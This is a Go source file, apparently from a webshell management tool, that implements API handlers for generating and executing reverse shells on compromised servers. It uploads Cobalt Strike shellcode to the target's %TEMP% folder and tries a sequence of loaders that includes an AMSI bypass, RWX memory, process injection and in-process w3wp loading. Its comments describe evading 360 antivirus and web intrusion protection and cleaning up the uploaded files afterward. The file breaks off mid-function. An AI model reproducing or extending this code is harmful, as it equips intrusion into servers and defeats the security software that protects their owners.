// revshell.go 是 Stage 8 的"反弹 Shell"接口（对等 web ReverseShellController）：
// 4 类别（normal/msf/cs/obfuscated）生成与直接执行 + 历史（reverse_shell_history 表）。
package api

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"math"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"
	"unicode/utf8"

	"aspartame/internal/engine"
	"aspartame/internal/engine/connection"
	"aspartame/internal/engine/revshell"
	"aspartame/internal/model"
)

type revshellRequest struct {
	Name     string `json:"name"`
	OS       string `json:"os"`
	Type     string `json:"type"`
	IP       string `json:"ip"`
	Port     any    `json:"port"` // 允许数字或字符串
	Category string `json:"category"`
	Method   string `json:"method"`
	// CSShellcodePath 是 CS raw Shellcode（.bin）在本机的文件路径（桌面端本机文件选择器传入）；
	// 拖拽导入时浏览器拿不到本机路径，改由 CSShellcodeB64 传文件字节。
	CSShellcodePath string `json:"csShellcodePath"`
	CSShellcodeB64  string `json:"csShellcodeB64"`
	CSShellcodeName string `json:"csShellcodeName"`
	// CSLoader 是 Shellcode 加载方式（见 revshell.ResolveCSLoader），空值默认 ps-amsi。
	CSLoader string `json:"csLoader"`
	// MethodName 是具体手法名（混淆类为 43 种方法之一），仅用于历史回填（RB9）。
	MethodName  string `json:"methodName"`
	MethodIndex any    `json:"methodIndex"`
}

func (req *revshellRequest) port() (int, string) {
	switch v := req.Port.(type) {
	case float64:
		if v != math.Trunc(v) {
			return 0, "端口号必须是数字"
		}
		n := int(v)
		if n <= 0 || n > 65535 {
			return 0, "端口号无效 (1-65535)"
		}
		return n, ""
	case string:
		if strings.TrimSpace(v) == "" {
			return 0, "请输入端口号"
		}
		n, err := strconv.Atoi(strings.TrimSpace(v))
		if err != nil {
			return 0, "端口号必须是数字"
		}
		if n <= 0 || n > 65535 {
			return 0, "端口号无效 (1-65535)"
		}
		return n, ""
	case nil:
		return 4444, ""
	}
	return 0, "端口号无效"
}

func (req *revshellRequest) methodIndex() *int {
	switch v := req.MethodIndex.(type) {
	case float64:
		n := int(v)
		return &n
	case string:
		if strings.TrimSpace(v) == "" {
			return nil
		}
		n, err := strconv.Atoi(strings.TrimSpace(v))
		if err != nil {
			return nil
		}
		return &n
	}
	return nil
}

func decodeRevshellRequest(w http.ResponseWriter, r *http.Request) (*revshellRequest, bool) {
	var req revshellRequest
	// 拖拽导入的 Shellcode 以 Base64 JSON 传递（4MB 原始字节 → 约 5.6MB Base64）。
	if err := json.NewDecoder(io.LimitReader(r.Body, 8<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return nil, false
	}
	req.Category = strings.ToLower(strings.TrimSpace(req.Category))
	if req.Category == "cs" {
		if strings.TrimSpace(req.Name) == "" {
			writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "缺少 name 参数"})
			return nil, false
		}
		req.CSShellcodePath = strings.TrimSpace(req.CSShellcodePath)
		req.CSShellcodeB64 = strings.TrimSpace(req.CSShellcodeB64)
		req.CSShellcodeName = strings.TrimSpace(req.CSShellcodeName)
		req.CSLoader = strings.TrimSpace(req.CSLoader)
		if req.CSShellcodePath == "" && req.CSShellcodeB64 == "" {
			writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "请选择或拖入 CS raw Shellcode 文件（.bin）"})
			return nil, false
		}
		if req.CSShellcodePath != "" && req.CSShellcodeB64 != "" {
			writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "Shellcode 文件路径与 Base64 不能同时提交"})
			return nil, false
		}
		return &req, true
	}
	if strings.TrimSpace(req.IP) == "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "请填写监听 IP"})
		return nil, false
	}
	if _, msg := req.port(); msg != "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": msg})
		return nil, false
	}
	return &req, true
}

// handleRevshellMethods 处理 GET /api/reverse-shell/methods。
func (s *Server) handleRevshellMethods(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		methodNotAllowed(w, http.MethodGet)
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true,
		"linux":   revshell.LinuxMethods(),
		"windows": revshell.WindowsMethods(),
		// RB10：逐方法说明文案（与名称同序）
		"linuxDescriptions":   revshell.LinuxMethodDescriptions(),
		"windowsDescriptions": revshell.WindowsMethodDescriptions(),
	})
}

const csShellcodeMaxBytes = 4 << 20

func validateCSShellcodeBytes(data []byte) string {
	if len(data) == 0 {
		return "Shellcode 文件为空"
	}
	if len(data) >= 2 && data[0] == 'M' && data[1] == 'Z' {
		return "所选文件是 PE/EXE，不是 CS raw Shellcode；请从 CS Payload Generator 生成 raw Shellcode（.bin）"
	}
	if len(data) >= 4 && data[0] == 0x7f && data[1] == 'E' && data[2] == 'L' && data[3] == 'F' {
		return "所选文件是 Linux ELF，不是 Windows CS Shellcode"
	}
	return ""
}

type csShellcodePlan struct {
	Data       []byte
	Name       string
	RemotePath string
	LoaderPath string
	LoaderData []byte
	Plan       revshell.CSShellcodePlan
}

// csTempDirCache 按目标 URL/卡片名缓存探测到的远端 %TEMP% 目录（进程内）。
var csTempDirCache sync.Map

// remoteTempDir 探测目标 %TEMP% 并缓存。临时 Shellcode/Loader 放 %TEMP% 而非
// Web 根目录：一来避开 360 等 Web 入侵防护对 Web 目录新建可执行文件的拦截，
// 二来 Web 目录文件变更还可能触发 AppDomain 回收导致隧道链丢失。
// 探测失败返回空串，由调用方回落到 WebShell 工作目录。
func (s *Server) remoteTempDir(ctx context.Context, card *model.Card) string {
	key := strings.TrimSpace(card.URL)
	if key == "" {
		key = strings.TrimSpace(card.Name)
	}
	if key != "" {
		if v, ok := csTempDirCache.Load(key); ok {
			if dir, _ := v.(string); dir != "" {
				return dir
			}
		}
	}
	probeCtx, cancel := context.WithTimeout(ctx, 8*time.Second)
	defer cancel()
	resp := s.engine.Exec(probeCtx, card, "echo %TEMP%", engine.ExecOptions{Timeout: 8 * time.Second})
	if resp == nil {
		return ""
	}
	for _, raw := range []string{resp.Body, resp.RawBody} {
		for _, line := range strings.Split(raw, "\n") {
			line = strings.TrimSpace(line)
			if len(line) >= 3 && line[1] == ':' && isDriveByte(line[0]) && strings.ContainsAny(line, `\/`) {
				dir := strings.TrimRight(strings.ReplaceAll(line, `\`, "/"), "/")
				if dir != "" && !strings.EqualFold(dir, "%TEMP%") {
					if key != "" {
						csTempDirCache.Store(key, dir)
					}
					return dir
				}
			}
		}
	}
	return ""
}

// invalidateTunnelChain 丢弃隧道链状态：请求超时后服务端可能仍跑完并推进了链，
// 客户端本地链已失步；立即失效可让下一次请求直接换根，不再排队等 440。
func (s *Server) invalidateTunnelChain(card *model.Card) {
	if s.engine == nil || card == nil {
		return
	}
	disp := s.engine.Dispatcher()
	if disp == nil || disp.Tunnel == nil {
		return
	}
	if inv, ok := disp.Tunnel.(interface {
		Invalidate(context.Context, *model.Card)
	}); ok {
		inv.Invalidate(context.Background(), card)
	}
}

// prepareCSShellcode 读取 Shellcode（本机路径或拖拽 Base64）、校验卡片/目标，
// 并确定目标临时路径与所选加载脚本。临时文件用内容哈希命名，保证预览与执行路径一致。
func (s *Server) prepareCSShellcode(ctx context.Context, card *model.Card, req *revshellRequest, known connection.OS) (*csShellcodePlan, string) {
	loaderID, msg := revshell.ResolveCSLoader(req.CSLoader)
	if msg != "" {
		return nil, msg
	}
	// 先做本地兼容性校验（例如 Classic ASP/PHP/JSP 不支持进程内 .NET 加载），
	// 避免无效加载方式还去探测 %TEMP% 浪费一次慢请求。
	if msg := revshell.CheckCSLoaderTarget(card, loaderID); msg != "" {
		return nil, msg
	}
	var data []byte
	var name string
	if req.CSShellcodeB64 != "" {
		raw, err := base64.StdEncoding.DecodeString(req.CSShellcodeB64)
		if err != nil {
			return nil, "Shellcode Base64 解码失败: " + err.Error()
		}
		if len(raw) > csShellcodeMaxBytes {
			return nil, "Shellcode 文件超过 4 MB 上限"
		}
		data = raw
		name = req.CSShellcodeName
		if name == "" {
			name = "shellcode.bin"
		}
	} else {
		raw, fname, err := readLocalUpload(req.CSShellcodePath, csShellcodeMaxBytes)
		if err != nil {
			return nil, "读取 Shellcode 失败: " + err.Error()
		}
		data, name = raw, fname
	}
	if msg := validateCSShellcodeBytes(data); msg != "" {
		return nil, msg
	}
	if !known.IsWindows() {
		return nil, "CS Shellcode 上线仅支持 Windows 目标"
	}
	// 优先放目标 %TEMP%（不在 Web 根目录下，避开 Web 入侵防护与 AppDomain 变更通知）；
	// 探测不到再回落到已验证的 WebShell 工作目录。
	dir := s.remoteTempDir(ctx, card)
	if dir == "" {
		ws, werr := s.engine.Files().Workspace(ctx, card)
		if werr != nil || strings.TrimSpace(ws) == "" {
			s.invalidateTunnelChain(card)
			return nil, "无法确定目标可写目录，无法上传 Shellcode"
		}
		dir = strings.TrimSpace(ws)
	}
	sum := sha256.Sum256(data)
	remotePath := joinRemotePath(strings.TrimSpace(dir), fmt.Sprintf("cs_%x.bin", sum[:6]))
	loaderPath := ""
	var loaderData []byte
	if loaderID == revshell.CSLoaderExe {
		loaderPath = joinRemotePath(strings.TrimSpace(dir), fmt.Sprintf("cs_%x.exe", sum[:6]))
		loaderData = revshell.CSShellcodeLoaderExe()
	}
	plan, msg := revshell.BuildCSShellcodePlan(card, remotePath, loaderID, loaderPath)
	if msg != "" {
		return nil, msg
	}
	return &csShellcodePlan{
		Data: data, Name: name, RemotePath: remotePath,
		LoaderPath: loaderPath, LoaderData: loaderData, Plan: plan,
	}, ""
}

// handleRevshellGenerate 处理 POST /api/reverse-shell/generate（预览，不发送）。
func (s *Server) handleRevshellGenerate(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	req, ok := decodeRevshellRequest(w, r)
	if !ok {
		return
	}
	if req.Category == "cs" {
		if s.store == nil {
			writeError(w, http.StatusServiceUnavailable, "no_store", "数据层未初始化")
			return
		}
		card := s.cardByName(w, r, req.Name)
		if card == nil {
			return
		}
		known := s.ensureCardOS(r.Context(), card)
		if known == connection.Unknown {
			writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "无法确定目标系统 OS，请先在卡片上执行“测试连接”"})
			return
		}
		// 预览探测限时 20s：目标忙/被拦截时快速失败并失效链，下一次请求直接换根，
		// 不再在服务端排队等 440。
		pctx, pcancel := context.WithTimeout(r.Context(), 20*time.Second)
		sc, msg := s.prepareCSShellcode(pctx, card, req, known)
		pcancel()
		if msg != "" {
			s.invalidateTunnelChain(card)
			writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": msg})
			return
		}
		interp := "powershell.exe"
		switch sc.Plan.Loader {
		case revshell.CSLoaderInProcPool, revshell.CSLoaderInProcThr:
			interp = "w3wp.exe"
		case revshell.CSLoaderExe:
			interp = "cmd.exe"
		}
		writeJSON(w, http.StatusOK, map[string]any{
			"success": true, "command": sc.Plan.Script,
			"osDetected": "windows", "interpreter": interp,
			"loader":     sc.Plan.Loader,
			"remotePath": sc.RemotePath, "shellcodeName": sc.Name, "shellcodeSize": len(sc.Data),
			"background": true,
		})
		return
	}
	port, _ := req.port()
	wsType := req.Type
	if wsType == "" {
		wsType = "PHP"
	}
	isWindows := strings.EqualFold(req.OS, "windows") || strings.EqualFold(req.Method, "windows")
	// 选中卡片时以卡片 OS 为准，禁止给 Windows 卡生成 Linux 命令（反之亦然）。
	if strings.TrimSpace(req.Name) != "" {
		card := s.cardByName(w, r, req.Name)
		if card == nil {
			return
		}
		known := s.ensureCardOS(r.Context(), card)
		if known == connection.Unknown {
			writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "无法确定目标系统 OS，请先在卡片上执行“测试连接”"})
			return
		}
		isWindows = known.IsWindows()
		wsType = strings.ToUpper(strings.TrimSpace(card.Type))
	}
	payload, errMsg := revshell.Preview(wsType, req.Category, req.Method, req.methodIndex(), req.IP, port, isWindows)
	if errMsg != "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": errMsg})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"success": true, "command": payload})
}

// csConsumeWait 是等待后台 PowerShell/Loader 读取并删除临时 .bin 的最长时间。
const csConsumeWait = 8 * time.Second

func csInterpreter(loader string) string {
	switch loader {
	case revshell.CSLoaderInProcPool, revshell.CSLoaderInProcThr:
		return "w3wp.exe"
	case revshell.CSLoaderExe:
		return "cmd.exe"
	}
	return "powershell.exe"
}

func csLoaderExePath(remotePath string) string {
	return strings.TrimSuffix(remotePath, ".bin") + ".exe"
}

func minDuration(a, b time.Duration) time.Duration {
	if a < b {
		return a
	}
	return b
}

func sleepCtx(ctx context.Context, d time.Duration) bool {
	if d <= 0 {
		return ctx.Err() == nil
	}
	t := time.NewTimer(d)
	defer t.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-t.C:
		return true
	}
}

// buildCSLoaderPlan 为指定加载方式生成计划（复用已准备/已上传的 Shellcode 路径）。
func buildCSLoaderPlan(card *model.Card, sc *csShellcodePlan, loader string) (revshell.CSShellcodePlan, string, string) {
	loaderID, msg := revshell.ResolveCSLoader(loader)
	if msg != "" {
		return revshell.CSShellcodePlan{}, "", msg
	}
	if msg := revshell.CheckCSLoaderTarget(card, loaderID); msg != "" {
		return revshell.CSShellcodePlan{}, "", msg
	}
	loaderPath := ""
	if loaderID == revshell.CSLoaderExe {
		loaderPath = csLoaderExePath(sc.RemotePath)
	}
	plan, msg := revshell.BuildCSShellcodePlan(card, sc.RemotePath, loaderID, loaderPath)
	return plan, loaderPath, msg
}

// waitShellcodeConsumed 轮询临时 Shellcode 是否已被加载器读取并删除。
// 加载脚本先 ReadAllBytes，再由 Add-Type 编译加载器，成功后才会删除 .bin；
// 因而 .bin 消失说明 PowerShell/Loader 确实启动并编译成功，可避免把被 360
// 拦截的空响应误判为加载成功。
func (s *Server) waitShellcodeConsumed(parent context.Context, card *model.Card, remotePath string, maxWait time.Duration) bool {
	deadline := time.Now().Add(maxWait)
	for {
		rem := time.Until(deadline)
		if rem <= 0 || parent.Err() != nil {
			return false
		}
		if !sleepCtx(parent, minDuration(1200*time.Millisecond, rem)) {
			return false
		}
		ct := 5 * time.Second
		if t := time.Until(deadline); t < ct {
			ct = t + 1500*time.Millisecond
		}
		cctx, cancel := context.WithTimeout(parent, ct)
		exists, err := s.engine.Files().Exists(cctx, card, remotePath)
		cancel()
		if err == nil && !exists {
			return true
		}
		if time.Now().After(deadline) || parent.Err() != nil {
			return false
		}
	}
}

// executeCSShellcodePlan 在已上传 Shellcode 的前提下执行一次加载器计划。
// verifyConsumed=true 时对后台 PowerShell/Loader.exe 方式轮询 .bin 是否被消费，
// 仅 HTTP 2xx 不再直接当作成功。cleanupOnFailure=true 时在明确失败（HTTP 非 2xx /
// 进程内 ERR）后删除临时 Shellcode 与 Loader.exe（单次发送路径）。
func (s *Server) executeCSShellcodePlan(parent context.Context, card *model.Card, sc *csShellcodePlan, plan revshell.CSShellcodePlan, loaderPath string, execTimeout, ctxTimeout time.Duration, verifyConsumed, cleanupOnFailure bool) map[string]any {
	started := time.Now()
	out := map[string]any{
		"success": false, "osDetected": "windows", "category": "cs",
		"method": "shellcode", "deliveryState": "unknown", "rawResponse": "",
		"interpreter": csInterpreter(plan.Loader), "loader": plan.Loader, "background": true,
	}
	elapsed := func() int64 { return time.Since(started).Milliseconds() }
	out["sentCommand"] = plan.Script
	out["remotePath"] = sc.RemotePath
	out["shellcodeName"] = sc.Name
	out["shellcodeSize"] = len(sc.Data)
	if loaderPath != "" {
		out["loaderPath"] = loaderPath
	}
	ctx, cancel := context.WithTimeout(parent, ctxTimeout)
	resp := s.engine.Exec(ctx, card, "", engine.ExecOptions{RawPayload: plan.Payload, Timeout: execTimeout})
	cancel()
	if resp != nil {
		if resp.Status > 0 {
			out["statusCode"] = resp.Status
		}
		raw := resp.RawBody
		if raw == "" {
			raw = resp.Body
		}
		out["rawResponse"] = clipRevshellResponse(raw)
	}
	const unknown = "执行结果未知，请先检查监听端，不要盲目重发。"
	cleanupShellcode := false
	chainBroken := false
	if revshell.IsInProcLoader(plan.Loader) {
		body := ""
		if resp != nil {
			body = strings.TrimSpace(resp.Body)
			if body == "" {
				body = strings.TrimSpace(resp.RawBody)
			}
		}
		switch {
		case resp == nil:
			chainBroken = true
			out["message"] = "目标无响应（可能被安全软件拦截或挂起）；" + unknown
		case resp.Err != nil:
			chainBroken = true
			out["message"] = "请求异常：" + resp.Err.Error() + "；" + unknown
		case resp.Status > 0 && (resp.Status < 200 || resp.Status >= 300 || !resp.OK):
			out["deliveryState"] = "failed"
			cleanupShellcode = true
			out["message"] = fmt.Sprintf("请求失败：HTTP %d；Shellcode 上传后未能触发加载，请检查目标与通道后重试。", resp.Status)
		case !resp.OK || resp.Status == 0:
			chainBroken = true
			out["message"] = "未收到有效响应；" + unknown
		case strings.HasPrefix(body, "ERR"):
			out["deliveryState"] = "failed"
			cleanupShellcode = true
			out["message"] = "进程内加载失败：" + body
		default:
			out["success"] = true
			out["deliveryState"] = "responded"
			out["message"] = "进程内 Shellcode 加载成功；请在 CS 客户端确认会话上线"
		}
	} else {
		// PowerShell / 独立 Loader.exe：后台启动；是否真正启动由后续 .bin 消费检测确认。
		switch {
		case resp == nil:
			chainBroken = true
			out["message"] = "目标无响应（可能被安全软件拦截或挂起）；" + unknown
		case resp.Err != nil:
			chainBroken = true
			out["message"] = "请求异常：" + resp.Err.Error() + "（可能被 360 拦截 PowerShell/Loader.exe 或目标繁忙）；" + unknown
		case resp.Status > 0 && (resp.Status < 200 || resp.Status >= 300 || !resp.OK):
			out["deliveryState"] = "failed"
			cleanupShellcode = true
			out["message"] = fmt.Sprintf("请求失败：HTTP %d；Shellcode 上传后未能触发加载，请检查目标与通道后重试。", resp.Status)
		case !resp.OK || resp.Status == 0:
			chainBroken = true
			out["message"] = "未收到有效响应；" + unknown
		default:
			out["success"] = true
			out["deliveryState"] = "responded"
			out["message"] = "Shellcode 已上传并在目标后台加载；请在 CS 客户端确认会话上线"
		}
	}
	if out["success"] == true && verifyConsumed && !revshell.IsInProcLoader(plan.Loader) {
		if !s.waitShellcodeConsumed(parent, card, sc.RemotePath, csConsumeWait) {
			out["success"] = false
			out["deliveryState"] = "unknown"
			out["message"] = "已下发加载命令，但未检测到加载器读取临时 Shellcode（PowerShell/Loader.exe 可能被 360 拦截或启动失败）"
		} else {
			out["message"] = "加载器已读取 Shellcode 并在目标后台执行；请在 CS 客户端确认会话上线"
		}
	}
	if out["success"] != true {
		if chainBroken {
			s.invalidateTunnelChain(card)
		}
		if cleanupOnFailure && cleanupShellcode && sc != nil {
			// 明确被目标拒绝或进程内返回 ERR 时才清理临时文件；
			// 超时/未知可能脚本仍在读取，不能抢先删除。
			cleanCtx, cleanCancel := context.WithTimeout(context.Background(), 15*time.Second)
			_ = s.engine.Files().Delete(cleanCtx, card, sc.RemotePath, false)
			if loaderPath != "" {
				_ = s.engine.Files().Delete(cleanCtx, card, loaderPath, false)
			}
			cleanCancel()
		}
	}
	out["elapsedMs"] = elapsed()
	return out
}

// runCSShellcodeAttempt 按指定加载方式执行一次 CS Shellcode 上线尝试
// （单次发送路径：准备 -> 上传 Shellcode/Loader.exe -> 执行 -> 归一化）。
func (s *Server) runCSShellcodeAttempt(parent context.Context, card *model.Card, req *revshellRequest, known connection.OS, loader string, execTimeout, ctxTimeout, uploadTimeout time.Duration) map[string]any {
	started := time.Now()
	r2 := *req
	r2.CSLoader = loader
	out := map[string]any{
		"success": false, "osDetected": "windows", "category": "cs",
		"method": "shellcode", "deliveryState": "unknown", "rawResponse": "",
		"interpreter": "powershell.exe", "loader": loader, "background": true,
	}
	elapsed := func() int64 { return time.Since(started).Milliseconds() }
	pctx, pcancel := context.WithTimeout(parent, 20*time.Second)
	sc, msg := s.prepareCSShellcode(pctx, card, &r2, known)
	pcancel()
	if msg != "" {
		out["message"] = msg
		out["elapsedMs"] = elapsed()
		return out
	}
	out["interpreter"] = csInterpreter(sc.Plan.Loader)
	out["sentCommand"] = sc.Plan.Script
	out["remotePath"] = sc.RemotePath
	out["shellcodeName"] = sc.Name
	out["shellcodeSize"] = len(sc.Data)

	upCtx, upCancel := context.WithTimeout(parent, uploadTimeout)
	up := s.engine.Files().Upload(upCtx, card, sc.RemotePath, sc.Data, true, nil)
	if up.Success && len(sc.LoaderData) > 0 {
		lup := s.engine.Files().Upload(upCtx, card, sc.LoaderPath, sc.LoaderData, true, nil)
		if !lup.Success {
			up = lup
			up.Message = "上传 Loader.exe 失败: " + lup.Message
			_ = s.engine.Files().Delete(upCtx, card, sc.RemotePath, false)
		}
	}
	upCancel()
	if !up.Success {
		s.invalidateTunnelChain(card)
		msg := up.Message
		if !strings.HasPrefix(msg, "上传 Loader.exe 失败:") {
			msg = "上传 Shellcode 失败: " + msg
		}
		out["deliveryState"] = "failed"
		out["message"] = msg
		out["elapsedMs"] = elapsed()
		return out
	}
	res := s.executeCSShellcodePlan(parent, card, sc, sc.Plan, sc.LoaderPath, execTimeout, ctxTimeout, true, true)
	res["elapsedMs"] = elapsed()
	return res
}

var csLoaderTestOrder = []string{
	revshell.CSLoaderInProcPool,
	revshell.CSLoaderInProcThr,
	revshell.CSLoaderPSObf,
	revshell.CSLoaderAMSI,
	revshell.CSLoaderDelegate,
	revshell.CSLoaderRX,
	revshell.CSLoaderRWX,
	revshell.CSLoaderInject,
	revshell.CSLoaderExe,
}

// handleRevshellTestAll 处理 POST /api/reverse-shell/test-all：
// 按顺序逐个尝试全部兼容的 CS Shellcode 加载方式，成功即停止并返回每次尝试结果。
// Shellcode 只上传一次（所有加载方式共用同一临时文件）；不兼容当前卡片的加载方式
// （例如 Classic ASP 上的进程内 .NET 加载）直接跳过，不访问目标。
func (s *Server) handleRevshellTestAll(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	req, ok := decodeRevshellRequest(w, r)
	if !ok {
		return
	}
	if req.Category != "cs" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "仅 Cobalt Strike Shellcode 支持一键测试全部加载方式"})
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	known := s.ensureCardOS(r.Context(), card)
	if known == connection.Unknown {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "无法确定目标系统 OS，请先在卡片上执行“测试连接”"})
		return
	}
	order := csLoaderTestOrder
	skipped := make(map[string]string)
	applicable := make([]string, 0, len(order))
	for _, loader := range order {
		if msg := revshell.CheckCSLoaderTarget(card, loader); msg != "" {
			skipped[loader] = msg
			continue
		}
		applicable = append(applicable, loader)
	}
	if len(applicable) == 0 {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "当前目标没有可用的 CS Shellcode 加载方式", "attempts": []any{}})
		return
	}
	overallCtx, overallCancel := context.WithTimeout(r.Context(), 120*time.Second)
	defer overallCancel()

	// 准备一次：读取 Shellcode、探测一次目标 %TEMP%、确定临时路径。
	r2 := *req
	r2.CSLoader = applicable[0]
	prepCtx, prepCancel := context.WithTimeout(overallCtx, 20*time.Second)
	sc, msg := s.prepareCSShellcode(prepCtx, card, &r2, known)
	prepCancel()
	if msg != "" {
		s.invalidateTunnelChain(card)
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": msg, "attempts": []any{}})
		return
	}
	attempts := make([]map[string]any, 0, len(order))

	// 仅上传一次 Shellcode：所有加载方式共用同一个临时文件，避免每个方式重复上传/超时。
	upTimeout := 35 * time.Second
	if dl, ok := overallCtx.Deadline(); ok {
		if rem := time.Until(dl); rem < upTimeout {
			upTimeout = rem
		}
	}
	upCtx, upCancel := context.WithTimeout(overallCtx, upTimeout)
	up := s.engine.Files().Upload(upCtx, card, sc.RemotePath, sc.Data, true, nil)
	upCancel()
	if !up.Success {
		s.invalidateTunnelChain(card)
		for _, loader := range order {
			amsg := "未执行：Shellcode 上传失败"
			if sk, ok := skipped[loader]; ok {
				amsg = "跳过：" + sk
			}
			attempts = append(attempts, map[string]any{
				"loader": loader, "success": false, "skipped": true, "elapsedMs": 0, "message": amsg,
			})
		}
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false, "message": "Shellcode 上传失败: " + up.Message, "attempts": attempts,
		})
		return
	}

	loaderExeUploaded := false
	winner := ""
	for _, loader := range order {
		if sk, ok := skipped[loader]; ok {
			attempts = append(attempts, map[string]any{
				"loader": loader, "success": false, "skipped": true, "elapsedMs": 0, "message": "跳过：" + sk,
			})
			continue
		}
		if overallCtx.Err() != nil {
			attempts = append(attempts, map[string]any{
				"loader": loader, "success": false, "skipped": true, "elapsedMs": 0,
				"message": "一键测试总时长已到，未尝试该方式",
			})
			continue
		}
		plan, loaderPath, pmsg := buildCSLoaderPlan(card, sc, loader)
		if pmsg != "" {
			attempts = append(attempts, map[string]any{
				"loader": loader, "success": false, "elapsedMs": 0, "message": pmsg,
			})
			continue
		}
		if loader == revshell.CSLoaderExe && !loaderExeUploaded {
			lTimeout := 15 * time.Second
			if dl, ok := overallCtx.Deadline(); ok {
				if rem := time.Until(dl); rem < lTimeout {
					lTimeout = rem
				}
			}
			lctx, lcancel := context.WithTimeout(overallCtx, lTimeout)
			lup := s.engine.Files().Upload(lctx, card, loaderPath, revshell.CSShellcodeLoaderExe(), true, nil)
			lcancel()
			if !lup.Success {
				attempts = append(attempts, map[string]any{
					"loader": loader, "success": false, "deliveryState": "failed", "elapsedMs": 0,
					"message": "上传 Loader.exe 失败: " + lup.Message,
				})
				continue
			}
			loaderExeUploaded = true
		}
		out := s.executeCSShellcodePlan(overallCtx, card, sc, plan, loaderPath, 5*time.Second, 8*time.Second, true, false)
		attempts = append(attempts, out)
		if success, _ := out["success"].(bool); success {
			winner = loader
			break
		}
	}
	if winner == "" {
		// 全部方式未成功后清理临时文件；加载脚本开头已 ReadAllBytes，
		// 即便某个加载器稍后才启动也不会再依赖磁盘文件。
		cctx, ccancel := context.WithTimeout(context.Background(), 15*time.Second)
		_ = s.engine.Files().Delete(cctx, card, sc.RemotePath, false)
		if loaderExeUploaded {
			_ = s.engine.Files().Delete(cctx, card, csLoaderExePath(sc.RemotePath), false)
		}
		ccancel()
	}
	resp := map[string]any{"success": winner != "", "attempts": attempts}
	if winner != "" {
		resp["loader"] = winner
		resp["message"] = "Shellcode 加载成功；请在 CS 客户端确认会话上线"
	} else {
		resp["message"] = "所有可用加载方式均未成功；请查看各方式返回信息或检查 360/CS 监听器"
	}
	writeJSON(w, http.StatusOK, resp)
}

// handleRevshellExecute 处理 POST /api/reverse-shell/execute（发送到目标执行）。
func (s *Server) handleRevshellExecute(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	req, ok := decodeRevshellRequest(w, r)
	if !ok {
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	port, _ := req.port()
	known := s.ensureCardOS(r.Context(), card)
	if known == connection.Unknown {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "无法确定目标系统 OS，请先在卡片上执行“测试连接”"})
		return
	}
	if req.Category == "cs" {
		out := s.runCSShellcodeAttempt(r.Context(), card, req, known, req.CSLoader, 12*time.Second, 18*time.Second, 45*time.Second)
		writeJSON(w, http.StatusOK, out)
		return
	}
	isWindows := known.IsWindows()
	wsType := strings.ToUpper(strings.TrimSpace(card.Type))
	payload, errMsg := revshell.PreviewWithEncryptor(card.Encryptor, wsType, req.Category, req.Method, req.methodIndex(), req.IP, port, isWindows)
	if errMsg != "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": errMsg})
		return
	}
	// 普通反弹 Shell：25s 执行 / 30s 上下文，避免长命令占住请求线程。
	ctx, cancel := context.WithTimeout(r.Context(), 30*time.Second)
	defer cancel()
	resp := s.engine.Exec(ctx, card, "", engine.ExecOptions{RawPayload: payload, Timeout: 25 * time.Second})

	osDetected, _ := revshellPlatform(isWindows)
	out := map[string]any{
		"success":       false,
		"osDetected":    osDetected,
		"category":      req.Category,
		"method":        req.Method,
		"deliveryState": "unknown",
		"rawResponse":   "",
	}
	if !strings.HasPrefix(payload, "ASEX") && utf8.ValidString(payload) {
		// 执行器池载荷是二进制，不能作为 JSON 文本回传。
		out["sentPayload"] = payload
	}
	if resp != nil {
		if resp.Status > 0 {
			out["statusCode"] = resp.Status
		}
		raw := resp.RawBody
		if raw == "" {
			raw = resp.Body
		}
		out["rawResponse"] = clipRevshellResponse(raw)
	}
	const unknown = "执行结果未知，请先检查监听端，不要盲目重发。"
	switch {
	case resp == nil:
		out["message"] = "目标无响应；" + unknown
	case resp.Err != nil:
		out["message"] = "请求异常：" + resp.Err.Error() + "；" + unknown
	case resp.Status > 0 && (resp.Status < 200 || resp.Status >= 300 || !resp.OK):
		out["deliveryState"] = "failed"
		out["message"] = fmt.Sprintf("请求失败：HTTP %d；不能据此判断命令是否已执行，请先检查监听端，不要盲目重发。", resp.Status)
	case !resp.OK || resp.Status == 0:
		out["message"] = "未收到有效响应；" + unknown
	case strings.TrimSpace(resp.Body) == "":
		out["message"] = "目标返回空响应；" + unknown
	default:
		out["success"] = true
		out["deliveryState"] = "responded"
	}
	if out["success"] != true {
		writeJSON(w, http.StatusOK, out)
		return
	}
	out["message"] = fmt.Sprintf("反弹 Shell 已发送至 %s（OS=%s, 类型=%s）。请在监听端确认是否收到连接。",
		card.Name, out["osDetected"], req.Category)
	// RB9：连同具体手法一起记入历史（混淆类记方法名，便于回填选择）。
	histMethod := firstNonEmpty(req.MethodName, req.Method)
